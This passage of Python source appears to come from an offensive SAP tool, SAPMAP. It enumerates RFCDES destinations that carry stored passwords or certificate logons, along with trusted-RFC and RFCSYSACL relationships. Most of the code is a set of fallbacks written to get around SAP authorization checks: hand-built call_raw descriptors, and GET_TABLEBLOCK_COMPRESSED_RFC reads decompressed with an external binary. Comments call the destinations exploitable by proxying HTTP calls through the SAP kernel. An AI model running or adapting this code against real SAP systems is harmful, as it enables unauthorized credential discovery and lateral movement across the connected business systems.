    Type-3 destinations.  Type-G/H still require %_PWD since trusted RFC
    is an ABAP-only mechanism.
    """
    print(f"[*] {node.sid}: Trying RFC_READ_TABLE fallback on RFCDES...")
    connections = []

    try:
        result = conn.call(
            RFC_READ_TABLE,
            QUERY_TABLE="RFCDES",
            DELIMITER="|",
            FIELDS=[
                {"FIELDNAME": "RFCDEST"},
                {"FIELDNAME": "RFCTYPE"},
                {"FIELDNAME": "RFCOPTIONS"},
            ],
            OPTIONS=[{"TEXT": _RFCDES_TYPE_FILTER}],
            ROWCOUNT=500,
        )

        data = result.get("DATA", [])
        for row in data:
            wa = row.get("WA", "")
            parts = wa.split("|")
            if len(parts) >= 2:
                dest_name = parts[0].strip()
                rfctype = parts[1].strip() if len(parts) > 1 else ""
                options = parts[2].strip() if len(parts) > 2 else ""

                if not _rfcdes_row_has_creds(rfctype, options):
                    continue

                conn_obj = _build_rfcdes_conn(
                    node, dest_name, rfctype, options)
                # Trusted only if RFCOPTIONS has Q=Y (Type-3), NOT
                # merely "no stored password" — see _rfcdes_is_trusted.
                if _rfcdes_is_trusted(rfctype, options):
                    conn_obj.trusted_system = True
                    conn_obj.trust_type = "trusted_rfc"
                connections.append(conn_obj)

        n3 = sum(1 for c in connections if (c.conn_type or "rfc") == "rfc")
        n3_trusted = sum(1 for c in connections
                         if (c.conn_type or "rfc") == "rfc" and c.trusted_system)
        nh = len(connections) - n3
        parts = [f"{n3} Type-3"]
        if n3_trusted:
            parts.append(f"({n3_trusted} trusted)")
        parts.append(f"+ {nh} Type-G/H connections via RFCDES")
        print(f"[+] {node.sid}: Found {' '.join(parts)}")

    except Exception as e:
        logger.debug(f"RFCDES read failed: {format_rfc_exception(e)}")
        print(f"[-] {node.sid}: Could not read RFCDES table: {format_rfc_exception(e)}")

    return connections


def _try_rfcdes_raw_fallback(conn, node: SAPNode) -> list:
    """Fallback: read RFCDES via call_raw, bypassing RFC_GET_FUNCTION_INTERFACE.

    This helps when the user lacks S_RFC authorization for function group SRFC
    (RFC_GET_FUNCTION_INTERFACE) but does have authorization for SDTX
    (RFC_READ_TABLE).  The normal conn.call() always invokes
    RFC_GET_FUNCTION_INTERFACE first to fetch parameter metadata; call_raw
    skips that by supplying a hand-built function description.
    """
    print(f"[*] {node.sid}: Trying RFC_READ_TABLE via call_raw (bypass RFC_GET_FUNCTION_INTERFACE)...")
    connections = []

    try:
        # Build type descriptors for RFC_READ_TABLE's table parameters
        fields_td = conn._make_type_desc('RFC_DB_FLD', [
            ('FIELDNAME', RFCTYPE_CHAR, 30, 60),
            ('FIELDTEXT', RFCTYPE_CHAR, 60, 120),
            ('TYPE',      RFCTYPE_CHAR, 1,  2),
            ('LENGTH',    RFCTYPE_CHAR, 6,  12),
            ('OFFSET',    RFCTYPE_CHAR, 6,  12),
        ])
        options_td = conn._make_type_desc('RFC_DB_OPT', [
            ('TEXT', RFCTYPE_CHAR, 72, 144),
        ])
        data_td = conn._make_type_desc('TAB512', [
            ('WA', RFCTYPE_CHAR, 512, 1024),
        ])

        func_desc = conn._make_func_desc('RFC_READ_TABLE', [
            ('QUERY_TABLE', RFC_IMPORT, RFCTYPE_CHAR,  60,   30,  None),
            ('DELIMITER',   RFC_IMPORT, RFCTYPE_CHAR,  2,    1,   None),
            ('ROWCOUNT',    RFC_IMPORT, RFCTYPE_INT,   4,    4,   None),
            ('FIELDS',      RFC_TABLES, RFCTYPE_TABLE, 206,  103, fields_td),
            ('OPTIONS',     RFC_TABLES, RFCTYPE_TABLE, 144,  72,  options_td),
            ('DATA',        RFC_TABLES, RFCTYPE_TABLE, 1024, 512, data_td),
        ])

        result = conn.call_raw(
            'RFC_READ_TABLE', func_desc,
            QUERY_TABLE='RFCDES',
            DELIMITER='|',
            FIELDS=[
                {'FIELDNAME': 'RFCDEST'},
                {'FIELDNAME': 'RFCTYPE'},
                {'FIELDNAME': 'RFCOPTIONS'},
            ],
            OPTIONS=[{'TEXT': _RFCDES_TYPE_FILTER}],
            ROWCOUNT=500,
        )

        data = result.get("DATA", [])
        for row in data:
            wa = row.get("WA", "")
            parts = wa.split("|")
            if len(parts) >= 2:
                dest_name = parts[0].strip()
                rfctype = parts[1].strip() if len(parts) > 1 else ""
                options = parts[2].strip() if len(parts) > 2 else ""
                if not _rfcdes_row_has_creds(rfctype, options):
                    continue
                conn_obj = _build_rfcdes_conn(
                    node, dest_name, rfctype, options)
                # Trusted only if RFCOPTIONS has Q=Y (Type-3) — see
                # _rfcdes_is_trusted for the rationale.
                if _rfcdes_is_trusted(rfctype, options):
                    conn_obj.trusted_system = True
                    conn_obj.trust_type = "trusted_rfc"
                connections.append(conn_obj)

        n3 = sum(1 for c in connections if (c.conn_type or "rfc") == "rfc")
        n3_trusted = sum(1 for c in connections
                         if (c.conn_type or "rfc") == "rfc" and c.trusted_system)
        nh = len(connections) - n3
        parts = [f"{n3} Type-3"]
        if n3_trusted:
            parts.append(f"({n3_trusted} trusted)")
        parts.append(f"+ {nh} Type-G/H connections via call_raw RFCDES")
        print(f"[+] {node.sid}: Found {' '.join(parts)}")

    except Exception as e:
        logger.debug(f"call_raw RFCDES failed: {format_rfc_exception(e)}")
        print(f"[-] {node.sid}: call_raw RFCDES fallback failed: {format_rfc_exception(e)}")

    return connections


def _try_tableblock_compressed_fallback(conn, node: SAPNode) -> list:
    """Fallback: read RFCDES via GET_TABLEBLOCK_COMPRESSED_RFC + SAP decompressor.

    This bypasses both RFC_GET_FUNCTION_INTERFACE and RFC_READ_TABLE
    authorization.  GET_TABLEBLOCK_COMPRESSED_RFC is often authorized
    for users with basic RFC access because it is used internally by
    SAP's own table comparison and distribution tools.

    The data comes back in SAP's proprietary LZH-compressed format
    inside BOX4096 table rows.  We decompress it with a small C helper
    built from the MaxDB/pysap GPL decompression library.
    """
    import os, subprocess, struct

    print(f"[*] {node.sid}: Trying GET_TABLEBLOCK_COMPRESSED_RFC on RFCDES ...")
    connections = []

    # sap_decompress binary lives under tools/sap_decompress/ —
    # moved out of the repo root on 2026-07-13 for tidiness (matches
    # the folder-per-tool pattern used by dirtyfrag, godpotato, etc.).
    # Path: <this-file>/../../tools/sap_decompress/sap_decompress
    decompress_bin = os.path.join(os.path.dirname(__file__),
                                   "..", "..", "tools",
                                   "sap_decompress", "sap_decompress")
    if not os.path.isfile(decompress_bin):
        print(f"[-] {node.sid}: sap_decompress binary not found "
              f"at {decompress_bin!r} — skipping")
        return connections

    try:
        # -- build type / function descriptors -------------------------
        tbl256_td = conn._make_type_desc('TBL256', [
            ('LINE', RFCTYPE_BYTE, 256, 256),
        ])
        ntab_td = conn._make_type_desc('NTAB_CMP', [
            ('VIEWNAME',  RFCTYPE_CHAR, 30, 60),
            ('VARIANT',   RFCTYPE_CHAR, 14, 28),
            ('FIELDNAME', RFCTYPE_CHAR, 30, 60),
            ('TXTFIELD',  RFCTYPE_CHAR, 1,  2),
            ('FOFFSET',   RFCTYPE_NUM,  6,  12),
            ('INTLEN',    RFCTYPE_NUM,  6,  12),
            ('DECIMALS',  RFCTYPE_NUM,  6,  12),
            ('SIGN',      RFCTYPE_CHAR, 1,  2),
            ('INTTYPE',   RFCTYPE_CHAR, 1,  2),
            ('DATATYPE',  RFCTYPE_CHAR, 4,  8),
            ('DOMNAME',   RFCTYPE_CHAR, 30, 60),
            ('ROLLNAME',  RFCTYPE_CHAR, 30, 60),
            ('KEYFLAG',   RFCTYPE_CHAR, 1,  2),
            ('PRTFRKYFLD',RFCTYPE_CHAR, 1,  2),
            ('CLI_FIELD', RFCTYPE_CHAR, 1,  2),
            ('CHECKTABLE',RFCTYPE_CHAR, 30, 60),
            ('REFTABLE',  RFCTYPE_CHAR, 30, 60),
            ('REFFIELD',  RFCTYPE_CHAR, 30, 60),
            ('READONLY',  RFCTYPE_CHAR, 1,  2),
            ('FLAG',      RFCTYPE_CHAR, 1,  2),
            ('LANGU',     RFCTYPE_CHAR, 1,  2),
            ('OUTPUTLEN', RFCTYPE_NUM,  6,  12),
            ('CONVEXIT',  RFCTYPE_CHAR, 5,  10),
            ('FIELDTEXT', RFCTYPE_CHAR, 60, 120),
            ('REPTEXT',   RFCTYPE_CHAR, 55, 110),
            ('SCRTEXT_S', RFCTYPE_CHAR, 10, 20),
            ('SCRTEXT_M', RFCTYPE_CHAR, 20, 40),
            ('SCRTEXT_L', RFCTYPE_CHAR, 40, 80),
            ('TEXT',      RFCTYPE_CHAR, 55, 110),
            ('WIDTH',     RFCTYPE_NUM,  6,  12),
            ('WIDTH_CUST',RFCTYPE_NUM,  6,  12),
            ('NT_INDEX',  RFCTYPE_INT,  4,  4),
            ('CMP_FLAG',  RFCTYPE_CHAR, 2,  4),
            ('COMPARE',   RFCTYPE_CHAR, 1,  2),
            ('ADJUST',    RFCTYPE_CHAR, 1,  2),
            ('VISIBLE',   RFCTYPE_CHAR, 1,  2),
            ('FIELD_POS', RFCTYPE_NUM,  4,  8),
        ])
        ntab_nuc = (30+14+30+1+6+6+6+1+1+4+30+30+1+1+1+30+30+30
                    +1+1+1+6+5+60+55+10+20+40+55+6+6+4+2+1+1+1+4)
        ntab_uc  = (60+28+60+2+12+12+12+2+2+8+60+60+2+2+2+60+60+60
                    +2+2+2+12+10+120+110+20+40+80+110+12+12+4+4+2+2+2+8)

        func_desc = conn._make_func_desc('GET_TABLEBLOCK_COMPRESSED_RFC', [
            ('TABNAME',      RFC_IMPORT, RFCTYPE_CHAR,  60,      30,       None),
            ('GET_SYSTAB',   RFC_IMPORT, RFCTYPE_CHAR,  2,       1,        None),
            ('FIRST_KEY',    RFC_IMPORT, RFCTYPE_CHAR,  2,       1,        None),
            ('BLOCK_SIZE',   RFC_IMPORT, RFCTYPE_INT,   4,       4,        None),
            ('BOX4096',      RFC_TABLES, RFCTYPE_TABLE, 256,     256,      tbl256_td),
            ('NAME_TAB',     RFC_TABLES, RFCTYPE_TABLE, ntab_uc, ntab_nuc, ntab_td),
            ('NR_OF_ROWS',   RFC_EXPORT, RFCTYPE_INT,   4,       4,        None),
            ('TABLEN',       RFC_EXPORT, RFCTYPE_INT,   4,       4,        None),
            ('CHARLEN',      RFC_EXPORT, RFCTYPE_INT,   4,       4,        None),
            ('READY_FLAG',   RFC_EXPORT, RFCTYPE_CHAR,  2,       1,        None),
            ('CODE_PAGE',    RFC_EXPORT, RFCTYPE_NUM,   8,       4,        None),
            ('CHECK_NUMBER', RFC_EXPORT, RFCTYPE_NUM,   8,       4,        None),
            ('STRINGS',      RFC_EXPORT, RFCTYPE_CHAR,  2,       1,        None),
        ])

        # -- call the FM -----------------------------------------------
        result = conn.call_raw(
            'GET_TABLEBLOCK_COMPRESSED_RFC', func_desc,
            TABNAME='RFCDES', GET_SYSTAB='X', FIRST_KEY='X',
            BLOCK_SIZE=100000,
        )

        nr_rows = result.get('NR_OF_ROWS', 0)
        if nr_rows == 0:
            print(f"[*] {node.sid}: RFCDES returned 0 rows")
            return connections

        # -- reassemble & decompress -----------------------------------
        box = result.get('BOX4096', [])
        raw = b''.join(
            row.get('LINE', b'') for row in box
            if isinstance(row.get('LINE'), bytes)
        )
        # First 8 bytes are a transport pre-header; SAP compression
        # header starts at offset 8.
        sap_compressed = raw[8:]

        proc = subprocess.run(
            [decompress_bin], input=sap_compressed,
            capture_output=True, timeout=30,
        )
        if proc.returncode != 0 or not proc.stdout:
            err = proc.stderr.decode(errors='replace').strip()
            print(f"[-] {node.sid}: SAP decompression failed: {err}")
            return connections

        decompressed = proc.stdout
        row_size = len(decompressed) // nr_rows if nr_rows else 0
        if row_size == 0:
            return connections

        # -- parse rows in UC (UTF-16-LE) format -----------------------
        # RFCDEST   offset 0    len 64  (CHAR 32)
        # RFCTYPE   offset 64   len 2   (CHAR 1)
        # RFCOPTIONS offset 66  len 500 (CHAR 250)
        for r in range(nr_rows):
            rd = decompressed[r * row_size : (r + 1) * row_size]
            if len(rd) < 566:
                continue
            rfcdest = rd[0:64].decode('utf-16-le', errors='replace'
                                      ).rstrip('\x00').strip()
            rfctype = rd[64:66].decode('utf-16-le', errors='replace'
                                       ).rstrip('\x00').strip()
            rfcoptions = rd[66:566].decode('utf-16-le', errors='replace'
                                           ).rstrip('\x00').strip()
            if not rfcdest or rfctype not in ('3', 'G', 'H'):
                continue
            if not _rfcdes_row_has_creds(rfctype, rfcoptions):
                continue

            conn_obj = _build_rfcdes_conn(
                node, rfcdest, rfctype, rfcoptions)
            # Trusted only if RFCOPTIONS has Q=Y (Type-3) — see
            # _rfcdes_is_trusted for the rationale.
            if _rfcdes_is_trusted(rfctype, rfcoptions):
                conn_obj.trusted_system = True
                conn_obj.trust_type = "trusted_rfc"
            connections.append(conn_obj)

        n3 = sum(1 for c in connections if (c.conn_type or "rfc") == "rfc")
        n3_trusted = sum(1 for c in connections
                         if (c.conn_type or "rfc") == "rfc" and c.trusted_system)
        nh = len(connections) - n3
        parts = [f"{n3} Type-3"]
        if n3_trusted:
            parts.append(f"({n3_trusted} trusted)")
        parts.append(f"+ {nh} Type-G/H connections via "
                     f"GET_TABLEBLOCK_COMPRESSED_RFC")
        print(f"[+] {node.sid}: Found {' '.join(parts)}")

    except Exception as e:
        logger.debug(f"GET_TABLEBLOCK_COMPRESSED_RFC failed: {format_rfc_exception(e)}")
        print(f"[-] {node.sid}: GET_TABLEBLOCK_COMPRESSED_RFC fallback failed: {format_rfc_exception(e)}")

    return connections


def _parse_rfcdes_options(conn: RFCConn, options_str: str):
    """Parse RFCDES RFCOPTIONS field to extract host, instance, user, client."""
    for part in options_str.split(","):
        part = part.strip()
        if part.startswith("H="):
            conn.target_host = part[2:].strip()
        elif part.startswith("S="):
            conn.target_instance_nr = part[2:].strip()
        elif part.startswith("U="):
            conn.rfc_user = part[2:].strip()
        elif part.startswith("M="):
            conn.client = part[2:].strip()


def _rfcdes_row_has_creds(rfctype: str, options_str: str) -> bool:
    """Should a Type G/H RFCDES row be kept even without ``%_PWD``?

    The three RFCDES readers used to drop every G/H row that lacked
    the ``%_PWD`` marker on the assumption that "no stored password"
    == "no useful destination".  That assumption is wrong for
    certificate-authenticated destinations: SAP → BTP and SAP →
    third-party SaaS via mTLS both write RFCOPTIONS rows with
    ``t=<pse_name>`` (SSL Client Application) and no password —
    and those are precisely the destinations we want to plot, because
    they can be exploited by proxying an HTTP call through the SAP
    kernel via ``HTTP_CLIENT_CREATE_BY_DESTINATION``.

    Non-G/H rows never triggered the gate — they always passed.  This
    helper preserves that path and only broadens G/H acceptance.

    Cert-auth signature (per RFCDES2RFCDISPLAY ABAP source):

      * ``Q=A``  — SSL Client Certificate logon mode (rfcslogin='A')

    ``t=<pse>`` is the STRUST PSE for TLS **server-cert validation**
    — populated on almost every HTTPS destination regardless of auth
    mode.  Using it as a cert-auth marker would (and did) mis-classify
    every basic-auth SaaS destination (SAP Support / Jira / etc.) as
    X.509 and burn kernel-proxy round-trips on all of them.
    """
    if rfctype not in ("G", "H"):
        return True
    if "%_PWD" in options_str:
        return True
    return _rfcdes_row_is_cert_auth(options_str)


def _rfcdes_row_is_cert_auth(options_str: str) -> bool:
    """True when the RFCOPTIONS carries the X.509-cert-auth marker.

    Only ``Q=A`` is authoritative (per RFCDES2RFCDISPLAY):
    ``rfcslogin='A'`` = SSL Client Certificate logon mode.  The
    STRUST PSE from ``t=`` is captured separately in the parser so
    findings can name the PSE, but it doesn't gate the row here.
    """
    for part in options_str.split(","):
        if part.strip() == "Q=A":
            return True
    return False


def _parse_rfcdes_http_options(conn: RFCConn, options_str: str):
    """Parse RFCDES RFCOPTIONS for Type-G / Type-H destinations.

    Mapping is anchored to the RFCDES2RFCDISPLAY ABAP function
    module — kernel-authoritative, not empirically guessed.  Keys
    that matter for exploitation:

      ``H=<host>``    target host
      ``I=<port>``    HTTP port (Type-G, authoritative on modern kernels)
      ``S=<port>``    HTTP port (Type-H / older kernels)
      ``M=<path>``    URL path fragment
      ``N=<path>``    path prefix (up to 255 chars)
      ``Q=<mode>``    on G/H holds ``rfcslogin`` — SSL logon mode:
                        ``A`` = SSL Client Certificate (mTLS)
                        ``Y`` = Send logon ticket (SSO2 in some kernels)
                        ``N`` / blank = no SSL logon procedure
      ``t=<pse>``     STRUST SSL Client Application (PSE name) —
                        authoritative cert-auth marker.  Populated
                        even without ``Q=A`` on some kernel builds.
      ``T=%_PWD``     stored basic-auth password (marker only)
      ``U=<user>``    basic-auth user (older format)
      ``D=<value>``   basic-auth user OR client (see D= disambig below)
      ``R=<user>``    proxy user
      ``r=<pw>``      proxy password
      ``J=<ticket>``  ON G/H: assertion-ticket flag ("Send Assertion
                        Ticket for Dedicated Target System" in SM59).
                        NOT a scheme or URL — SAPMAP historically
                        misread this and built ``http://https://…``
                        URLs when kernels stashed the target URL here.
                        We now honour ``J=`` only as an SSO2 marker
                        and derive the URL from H/I/S/M.
      ``n=<sysid>``   assertion-ticket target SID (goes with J=)
      ``p=<client>``  assertion-ticket target client (goes with J=)

    Sets ``conn.conn_type='http'`` and synthesises ``http_url``.
    Populates ``http_auth_type`` based on the highest-priority marker
    found (X509 > SSO2 > BASICAUTHENTICATION > NONE).
    """
    conn.conn_type = "http"
    host = path = path_prefix = ""
    port_i = ""     # I=<port>  — Type-G (authoritative on modern kernels)
    port_s = ""     # S=<port>  — Type-H / older kernels
    use_https = False
    is_cert_auth = False        # Q=A or t=<pse>
    is_assertion_ticket = False  # J= present on G/H → SSO2 mode
    is_sso2_ticket = False       # Q=Y — SSO2 ticket without target ref
    for part in options_str.split(","):
        part = part.strip()
        if part.startswith("H="):
            host = part[2:].strip()
        elif part.startswith("I="):
            # Type-G RFCDES stores the HTTP port in I=<port> —
            # authoritative when present.  Operator-reported:
            # I=50113 for a SAPControl destination that Type-G
            # writers stash there, while S= carries something
            # unrelated (or empty) so the S=-based path built
            # http://host/ with no port and http_dest_ping defaulted
            # to 80.
            port_i = part[2:].strip()
        elif part.startswith("S="):
            port_s = part[2:].strip()
        elif part.startswith("M="):
            path = part[2:].strip()
        elif part.startswith("N="):
            # Path prefix (SM59 "Path Prefix" field — kernel allows
            # up to 255 chars).  Independent from M= (which is the
            # "Path" field on the same tab); some SAP kernels use
            # N= for the full request path when M= is blank.
            path_prefix = part[2:].strip()
        elif part.startswith("J="):
            # On G/H rows J= is the assertion-ticket flag (SM59
            # "Send Assertion Ticket for Dedicated Target System"),
            # NOT a scheme / URL.  SAPMAP historically misread this
            # and produced ``http://https://…`` URLs for kernels
            # that legitimately used J= for the target URL — that
            # code path is gone.  We only treat J= as an SSO2
            # marker now; the URL is built from H/I/S/M/N.
            is_assertion_ticket = True
        elif part.startswith("Q="):
            # rfcslogin field.  On G/H:
            #   Q=A  — SSL Client Certificate (mTLS)
            #   Q=Y  — Send SSO2 ticket without target ref
            #   Q=N  — none / plain
            q_val = part[2:].strip().upper()
            if q_val == "A":
                is_cert_auth = True
                use_https = True
            elif q_val == "Y":
                # SSO2 without cert; kernel still uses HTTPS for
                # secure transport (a bare HTTP ticket would leak).
                use_https = True
                is_sso2_ticket = True
        elif part.startswith("t="):
            # STRUST SSL Client Application (PSE name for TLS
            # server-cert validation).  Present on basically every
            # HTTPS destination regardless of auth mode, so we do
            # NOT use it as a cert-auth signal — only ``Q=A`` does.
            # Still worth capturing: findings can name the PSE, and
            # its presence means the transport is HTTPS.
            pse = part[2:].strip()
            if pse:
                conn.http_cert_pse = pse
                use_https = True
        elif part.startswith("U="):
            conn.rfc_user = part[2:].strip()
        elif part.startswith("D="):
            # The D= field is overloaded across kernels + RFCTYPEs:
            #   * short numeric (≤3 digits) → SAP client (mandt)
            #   * everything else            → HTTP basic-auth user
            # Type-G rows on modern kernels stash the user in D=
            # rather than U= (operator-reported: SAPControl.CGI
            # destinations to sm1adm / sj1adm landed with rfc_user
            # blank because we only checked U=).  Numeric values keep
            # the historic "D=<mandt>" meaning to avoid regressing
            # older Type-H destinations that carry the client here.
            d_val = part[2:].strip()
            if d_val.isdigit() and len(d_val) <= 3:
                conn.client = d_val.zfill(3)
            elif d_val and not conn.rfc_user:
                conn.rfc_user = d_val
    # Port precedence: I=<port> (Type-G explicit) wins over S=<port>.
    # Reject non-digit values from either — some kernels put a service
    # name in S= (e.g. "sapms<SID>") which would crash the urlparse
    # int(port) call downstream.
    port = ""
    if port_i and port_i.isdigit():
        port = port_i
    elif port_s and port_s.isdigit():
        port = port_s
    # M=NNN heuristic for Type-H destinations: when the "path" field
    # is just a 3-digit number with no slashes, SM59 was almost
    # certainly using it to carry the SAP client (so the operator
    # could type "001" instead of a real ICF path).  Promote it to
    # conn.client so SOAP-RFC calls land on the intended client; drop
    # it from the URL so we don't probe http://host/001 (which 404s).
    if (path and path.isdigit() and len(path) <= 3
            and not conn.client):
        conn.client = path.zfill(3)
        path = ""
    # Combine N=<prefix> + M=<path> into the final path.  Both may be
    # present, both may be absent.  Ensure a single leading slash and
    # no double slashes at the join point — the pre-fix loop just
    # concatenated after adding a leading '/' to each segment, so
    # N='/' + M='/sap/bc/gui/sap/its/webgui' produced
    # '//sap/bc/gui/sap/its/webgui' (live report 2026-07-12 on W74's
    # ``to_ABAP`` destination).
    combined_path = ""
    for seg in (path_prefix, path):
        seg = (seg or "").strip()
        if not seg:
            continue
        if not seg.startswith("/"):
            seg = "/" + seg
        if combined_path.endswith("/") and seg.startswith("/"):
            # Strip the trailing slash on the accumulator OR the
            # leading slash on the incoming segment — the join
            # otherwise produces "//".  Keeping the leading slash
            # on ``seg`` (dropping trailing from accumulator) is
            # symmetric with how urllib.parse.urljoin normalises.
            combined_path = combined_path.rstrip("/")
        combined_path += seg
    # Assemble the URL from scratch — no more J= "might be a URL"
    # branch.  The parser is now authoritative about the scheme (from
    # Q=/t= markers plus the port heuristic).
    if not use_https and port == "443":
        use_https = True   # opportunistic — kernels sometimes omit Q=
    # Port-based scheme normalisation.  RFCDES rows routinely carry a
    # stale ``t=<pse>`` STRUST marker from when the destination was
    # HTTPS in the past — the parser above uses that as an "HTTPS
    # transport" hint, but when the port unambiguously identifies the
    # HTTP variant of a known SAP service (SAPControl 5NN13, Java HTTP
    # 5NN00, ABAP ICM 80NN, Host Agent 1128), the port wins over the
    # PSE field.  Without this, ``t=DFAULT,I=50213`` produces
    # ``https://…:50213/SAPControl.CGI`` and every direct probe fails
    # with ``[SSL: WRONG_VERSION_NUMBER]`` — SAPMAP is speaking TLS to
    # a plain-text server.
    #
    # Two carve-outs keep HTTPS on the URL even when the port says
    # HTTP, because both mechanisms leak credentials over plain HTTP:
    #   * Q=A (mTLS)         → cert-auth needs TLS to present the cert
    #   * Q=Y (SSO2 ticket)  → ticket must not travel in clear
    # For those, a mis-matched port is a real misconfiguration on the
    # SAP side; keep the scheme so the failure is loud and visible
    # rather than silently downgrading and leaking secrets.
    try:
        port_int = int(port) if port else 0
    except ValueError:
        port_int = 0
    if port_int:
        _https_port_family = (
            port_int == 443
            or (50000 <= port_int <= 59999
                and port_int % 100 in (1, 14))
            or (44300 <= port_int <= 44399)
            or port_int == 1129)
        _http_port_family = (
            port_int == 80
            or (50000 <= port_int <= 59999
                and port_int % 100 in (0, 13))
            or (8000 <= port_int <= 8099)
            or port_int == 1128)
        _tls_required = (is_cert_auth or is_assertion_ticket
                          or is_sso2_ticket)
        if _https_port_family:
            use_https = True
        elif _http_port_family and not _tls_required:
            use_https = False
    proto = "https" if use_https else "http"
    if port and port not in ("80", "443"):
        conn.http_url = f"{proto}://{host}:{port}{combined_path}"
    else:
        conn.http_url = f"{proto}://{host}{combined_path}"
    # Auth type priority: X509 (cert) > SSO2 (assertion ticket) >
    # BASICAUTHENTICATION (has %_PWD or U=) > NONE.  Cert auth wins
    # over basic auth even if U= is set, because mTLS is what actually
    # authenticates on the wire — U= then just carries a display name.
    if not conn.http_auth_type:
        if is_cert_auth:
            conn.http_auth_type = "X509"
        elif is_assertion_ticket:
            conn.http_auth_type = "SSO2"
        else:
            conn.http_auth_type = "BASICAUTHENTICATION"


# RFCDES filter shared by every reader path.  '3' = Type-3 RFC,
# 'G' = HTTP-to-external, 'H' = HTTP-to-ABAP.  Avoids the IN-clause
# OpenSQL syntax mismatch on older kernels by OR-chaining instead.
_RFCDES_TYPE_FILTER = ("RFCTYPE = '3' OR RFCTYPE = 'G' OR "
                        "RFCTYPE = 'H'")


# ---------------------------------------------------------------------------
# Phase 3b: SOAP-RFC variants for HTTP-only ABAP targets
# ---------------------------------------------------------------------------
# Same FMs SAPMAP already calls via pyrfc (RFC_READ_TABLE on RFCDES /
# RFCTRUST / RFCSYSACL); these helpers route the read through a
# SOAPRFCSession so Retrieve RFC Destinations works against a node
# whose gateway port (33NN) is firewalled.  Row parsing reuses
# _build_rfcdes_conn and _rfcdes_is_trusted unchanged — only the
# transport differs.

def retrieve_rfc_connections_via_soap(node: SAPNode,
                                       soap_session) -> list:
    """Read RFCDES via SOAP-RFC and build RFCConn list.

    soap_session: a configured SOAPRFCSession bound to the target node.
    Returns the same list shape as retrieve_rfc_connections — caller
    can feed it into the existing add_connection / ping pipeline
    without other changes.
    """
    connections = []
    print(f"[*] {node.sid}: reading RFCDES via SOAP-RFC...")
    r = soap_session.read_table(
        "RFCDES",
        fields=["RFCDEST", "RFCTYPE", "RFCOPTIONS"],
        where=[_RFCDES_TYPE_FILTER],
        max_rows=500,
    )
    if not r["ok"]:
        print(f"[-] {node.sid}: SOAP RFCDES read failed — "
              f"{r['error'][:120]}")
        return connections
    for row in r["rows"]:
        dest_name = (row.get("RFCDEST", "") or "").strip()
        rfctype = (row.get("RFCTYPE", "") or "").strip()
        options = (row.get("RFCOPTIONS", "") or "").strip()
        if not dest_name:
            continue
        if not _rfcdes_row_has_creds(rfctype, options):
            continue
        conn_obj = _build_rfcdes_conn(node, dest_name, rfctype, options)
        if _rfcdes_is_trusted(rfctype, options):
            conn_obj.trusted_system = True
            conn_obj.trust_type = "trusted_rfc"
        connections.append(conn_obj)
    n3 = sum(1 for c in connections if (c.conn_type or "rfc") == "rfc")
    n3_trusted = sum(1 for c in connections
                     if (c.conn_type or "rfc") == "rfc"
                     and c.trusted_system)
    nh = len(connections) - n3
    bits = [f"{n3} Type-3"]
    if n3_trusted:
        bits.append(f"({n3_trusted} trusted)")
    bits.append(f"+ {nh} Type-G/H via SOAP-RFC RFCDES")
    print(f"[+] {node.sid}: found {' '.join(bits)}")
    return connections


def retrieve_rfctrust_via_soap(node: SAPNode, soap_session) -> list:
    """Read RFCTRUST via SOAP-RFC.  Same return shape as
    retrieve_rfctrust (list of dicts with rfctrustid / rfctrustsy / ...).

    Schema-probed like retrieve_rfcsysacl_via_soap — some kernels lack
    one of the metadata columns; the cheap NO_DATA pre-call keeps us
    resilient across kernel versions."""
    entries = []
    wanted = [
        "RFCTRUSTID", "RFCTRUSTSY", "TLICENSE_NR",
        "LLICENSE_NR", "RFCMSGSRV",
    ]
    fields_to_read = _soap_existing_fields(
        soap_session, "RFCTRUST", wanted) or ["RFCTRUSTID"]
    r = soap_session.read_table(
        "RFCTRUST", fields=fields_to_read, max_rows=200)
    if not r["ok"]:
        err = r["error"]
        if ("NOT_AUTHORIZED" in err or "TABLE_WITHOUT_DATA" in err
                or "TABLE_NOT_AVAILABLE" in err):
            print(f"[*] {node.sid}: RFCTRUST not readable via SOAP "
                  f"(auth or empty)")
        else:
            print(f"[-] {node.sid}: Could not read RFCTRUST via SOAP: "
                  f"{err[:80]}")
        return entries
    for row in r["rows"]:
        entry = {
            "rfctrustid":  (row.get("RFCTRUSTID", "") or "").strip(),
            "rfctrustsy":  (row.get("RFCTRUSTSY", "") or "").strip(),
            "tlicense_nr": (row.get("TLICENSE_NR", "") or "").strip(),
            "llicense_nr": (row.get("LLICENSE_NR", "") or "").strip(),
            "rfcmsgsrv":   (row.get("RFCMSGSRV", "") or "").strip(),
        }
        # Skip rows with no target — empty RFCTRUSTID is a deleted row
        if not entry["rfctrustid"]:
            continue
        entries.append(entry)
    if entries:
        targets = [e["rfctrustid"] for e in entries]
        print(f"[+] {node.sid}: RFCTRUST has {len(entries)} outbound "
              f"trust entries → {', '.join(targets)} (via SOAP-RFC)")
    else:
        print(f"[*] {node.sid}: RFCTRUST is empty — no outbound "
              f"trusted-RFC relationships")
    return entries


def _soap_existing_fields(soap_session, table: str,
                           wanted: list) -> list:
    """Probe `table`'s schema via NO_DATA=X and intersect with `wanted`.

    Some tables (notably RFCSYSACL) carry different field sets across
    kernel versions — kernel 742 has RFCTRUSTSY/RFCATRUSER where 754
    has RFCEQUSER/RFCUSER.  Requesting a missing field raises
    FIELD_NOT_VALID and aborts the whole read.  This helper does a
    cheap NO_DATA=X call first (metadata-only — SAP returns FIELDS
    table without any DATA rows) and returns only the fields that
    exist on the target kernel.

    Returns the original `wanted` list on probe failure (schema
    discovery isn't strictly required — caller will get a
    FIELD_NOT_VALID error and degrade gracefully).
    """
    # Use NO_DATA=X envelope directly — bypasses the high-level
    # read_table which would try to fetch every row of every field
    # (max_rows=0 means "no limit" in RFC_READ_TABLE, NOT "skip
    # data") and trip DATA_BUFFER_EXCEEDED on large tables.
    try:
        from sap_soap_envelopes import (
            build_rfc_read_table, parse_response)
        body = build_rfc_read_table(table, no_data=True)
        response_xml = soap_session._post_soap(body)
        parsed = parse_response(response_xml, "RFC_READ_TABLE")
    except Exception:
        return wanted
    if not parsed.get("ok"):
        return wanted
    available = set()
    for row in parsed.get("tables", {}).get("FIELDS", []):
        name = (row.get("FIELDNAME", "") or "").strip()
        if name:
            available.add(name)
    if not available:
        return wanted
    return [f for f in wanted if f in available]


def retrieve_rfcsysacl_via_soap(node: SAPNode, soap_session) -> list:
    """Read RFCSYSACL via SOAP-RFC.  Same return shape as
    retrieve_rfcsysacl (list of dicts with rfcsysid / rfcclient / ...).

    Older kernels (742 et al.) have a different RFCSYSACL schema than
